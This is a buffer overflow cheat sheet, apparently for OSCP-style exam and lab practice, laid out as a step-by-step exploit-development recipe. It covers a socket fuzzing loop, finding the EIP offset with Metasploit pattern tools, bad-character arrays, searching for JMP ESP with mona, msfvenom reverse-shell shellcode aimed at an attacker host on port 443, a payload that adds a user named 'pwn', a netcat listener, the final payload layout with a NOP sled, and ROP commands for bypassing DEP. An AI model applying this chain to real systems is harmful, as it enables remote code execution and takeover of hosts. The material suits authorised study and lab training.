---
title: "Buffer Overflow Cheat Sheet: EIP Offsets, Bad Chars and Shellcode"
description: >-
  32-bit stack buffer overflow references for fuzzing, EIP offsets, bad characters, return addresses, shellcode, NOP sleds and DEP or ROP considerations.
icon: memory
layout:
  width: default
  title:
    visible: true
  description:
    visible: true
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: true
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
  anchors:
    visible: true
---

# Buffer Overflow

## Buffer Overflow — Cheat Sheet

{% hint style="info" %}
**What is Buffer Overflow?**

A buffer overflow occurs when an operation writes beyond a buffer's bounds. The consequence depends on overwritten data, memory layout, and protections; start with a reproducible crash and establish which bytes influence the fault.
{% endhint %}

<details open>

<summary>1. Fuzzing &amp; Triggering the Crash</summary>

{% code title="Baseline buffer generation" overflow="wrap" %}
```bash
python3 -c 'print("A" * 100)'
```
{% endcode %}

{% code title="Network service fuzzing loop" overflow="wrap" %}
```text
buffer = "A" * 100
while True:
    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        s.connect((ip, port))
        s.send(bytes(buffer + "\r\n", "latin-1"))
        s.close()
        print("Sent: %d bytes" % len(buffer))
        buffer += "A" * 100
    except:
        print("Crashed at %d bytes" % len(buffer))
        sys.exit(0)
```
{% endcode %}

{% code title="Alternative: protocol-aware fuzzing" overflow="wrap" %}
```text
spike: tcp generic fuzzer
generic_send_tcp <ip> <port> <spike_script> 0 0
```
{% endcode %}

{% code title="Immunity Debugger + mona setup" overflow="wrap" %}
```text
!mona config -set workingfolder c:\mona\%p
```
{% endcode %}

</details>

<details open>

<summary>2. Controlling EIP (Offset Discovery)</summary>

{% code title="Kali: Metasploit pattern_create" overflow="wrap" %}
```bash
msf-pattern_create -l 400
```
{% endcode %}

{% code title="Direct Ruby tool path" overflow="wrap" %}
```text
/usr/share/metasploit-framework/tools/exploit/pattern_create.rb -l 400
```
{% endcode %}

{% code title="Kali: Metasploit pattern_offset" overflow="wrap" %}
```bash
msf-pattern_offset -l 400 -q 39694438
```
{% endcode %}

{% code title="Immunity Debugger + mona" overflow="wrap" %}
```text
!mona findmsp -distance 400
```
{% endcode %}

{% code title="EIP control verification" overflow="wrap" %}
```text
offset = 524
payload = "A" * offset + "B" * 4 + "C" * 200
```
{% endcode %}

</details>

<details open>

<summary>3. Finding Bad Characters</summary>

{% code title="\x00 (null) is almost always bad" overflow="wrap" %}
```text
badchars = (
  b"\x01\x02\x03\x04\x05\x06\x07\x08\x09\x0a\x0b\x0c\x0d\x0e\x0f\x10"
  b"\x11\x12\x13\x14\x15\x16\x17\x18\x19\x1a\x1b\x1c\x1d\x1e\x1f\x20"
  ... through \xff )
```
{% endcode %}

{% code title="Byte range generation" overflow="wrap" %}
```bash
for ($i = 0x01; $i -le 0xff; $i++) {[char][byte]$i}
```
{% endcode %}

{% code title="Immunity Debugger + mona" overflow="wrap" %}
```text
!mona bytearray -b "\x00"
```
{% endcode %}

{% code title="Automated bad char comparison" overflow="wrap" %}
```text
!mona compare -f c:\mona\bytearray.bin -a <ESP_address>
```
{% endcode %}

</details>

<details open>

<summary>4. Finding a Return Address (JMP ESP)</summary>

{% code title="Immunity Debugger + mona (preferred)" overflow="wrap" %}
```text
!mona jmp -r esp -cpb "\x00\x0a\x0d"
```
{% endcode %}

{% code title="Module protection audit" overflow="wrap" %}
```text
!mona modules
```
{% endcode %}

{% code title="Get the opcode to search for" overflow="wrap" %}
```text
msf-nasm_shell
nasm > jmp esp
```
{% endcode %}

{% code title="Little-endian packing for EIP" overflow="wrap" %}
```text
ret = struct.pack("<I", 0x625011af)
```
{% endcode %}

{% code title="Linux: GDB + PEDA" overflow="wrap" %}
```text
gdb-peda$ jmpcall esp
```
{% endcode %}

</details>

<details open>

<summary>5. Generating Shellcode (msfvenom)</summary>

{% code title="Most common OSCP payload" overflow="wrap" %}
```bash
msfvenom -p windows/shell_reverse_tcp LHOST=10.10.14.5 LPORT=443 EXITFUNC=thread -b "\x00\x0a\x0d" -f python -v shellcode
```
{% endcode %}

{% code title="Encoder to remove bad chars" overflow="wrap" %}
```bash
msfvenom -p windows/shell_reverse_tcp LHOST=10.10.14.5 LPORT=443 -b "\x00" -f c -e x86/shikata_ga_nai
```
{% endcode %}

{% code title="Linux x86 target" overflow="wrap" %}
```bash
msfvenom -p linux/x86/shell_reverse_tcp LHOST=10.10.14.5 LPORT=443 -f python -b "\x00\x0a\x0d"
```
{% endcode %}

{% code title="No-network / command execution" overflow="wrap" %}
```bash
msfvenom -p windows/exec CMD="net user pwn Password123! /add" -b "\x00" -f python
```
{% endcode %}

{% code title="Catch the reverse shell" overflow="wrap" %}
```bash
nc -nvlp 443
```
{% endcode %}

</details>

<details open>

<summary>6. Final Exploit, NOP Sled &amp; DEP/ROP</summary>

{% code title="Standard exploit structure" overflow="wrap" %}
```text
payload = "A"*offset + ret + "\x90"*16 + shellcode
```
{% endcode %}

{% code title="Landing pad before shellcode" overflow="wrap" %}
```text
nops = "\x90" * 16
```
{% endcode %}

{% code title="DEP bypass via ROP" overflow="wrap" %}
```text
!mona ropchain -m "module1,module2" -cpb "\x00\x0a\x0d"
```
{% endcode %}

{% code title="Manual ROP gadget hunting" overflow="wrap" %}
```text
!mona rop -m *.dll -cpb "\x00\x0a\x0d"
```
{% endcode %}

{% code title="Linux: ROPgadget for NX bypass" overflow="wrap" %}
```text
ROPgadget --binary ./vuln --only "pop|ret"
```
{% endcode %}

</details>
